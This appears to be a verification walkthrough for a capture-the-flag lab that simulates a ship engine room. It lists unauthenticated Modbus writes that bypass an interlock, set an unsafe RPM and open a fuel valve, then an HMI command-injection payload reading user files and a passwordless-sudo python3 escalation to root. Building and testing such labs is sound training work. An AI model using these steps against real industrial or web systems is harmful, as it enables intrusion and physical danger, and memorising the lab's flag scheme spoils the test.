# Fathomline — Engine Room: live-platform walkthrough

Verified end to end through a real orchestrator-provisioned instance
(Docker backend), attacking entirely from outside the container: real
unauthenticated Modbus TCP reads/writes (FC01/03/04/05/06/0x11)
against a real from-scratch PLC simulator — including forcing a real
overspeed trip and a real unsafe fuel/RPM state via real writes — plus
a real HTML/`robots.txt`-style recon leak and a real OS
command-injection RCE through the HMI web app, finished with a real
`sudo python3` GTFOBins root escalation. No bugs found; the box's own
`vm/scripts/modbus_verify_tool.py` (a dependency-free Modbus/HTTP
client) ran unmodified against the live Docker instance and recovered
all 10 flags on the first attempt.

## Full verified chain

```
python3 vm/scripts/modbus_verify_tool.py <host> <modbus_port> <http_port>
```

which performs, against the real services:

1. `read_holding(10, 40)` — Flag 1, plaintext in holding registers
2. `read_coils(100, 120)` — Flag 2, packed into coil bits
3. `read_input(40, 40)` — Flag 3, plaintext in input registers
4. `write_coil(2, True)` (bypass interlock) + `write_register(0, 1400)`
   (unsafe RPM setpoint) + `write_coil(1, True)` (open fuel valve) —
   then poll `read_holding(60, 40)` for a real overspeed-trip flag
   (Flag 4) and `read_holding(110, 40)` for a real unsafe-state trip
   flag (Flag 5)
6. `report_slave_id()` (FC 0x11) — Flag 6
7. `GET /` on the HMI web app — Flag 7 in the index page
8. `POST /maintenance host=127.0.0.1; cat /home/hmi/user.txt` — real OS
   command injection — Flag 8
9. same injection vector, `cat /home/hmi/notes.txt` — Flag 9
10. same injection vector, `sudo python3 -c "print(open('/root/root.txt').read())"`
    (passwordless sudo on `python3`, a classic GTFOBins escalation) —
    Flag 10

All 10 values were cross-checked directly against
`hmac.new(team_secret, f"fathomline-god-engineroom:{n}", sha256).hexdigest()[:10]`
for n=1..10 and matched exactly.
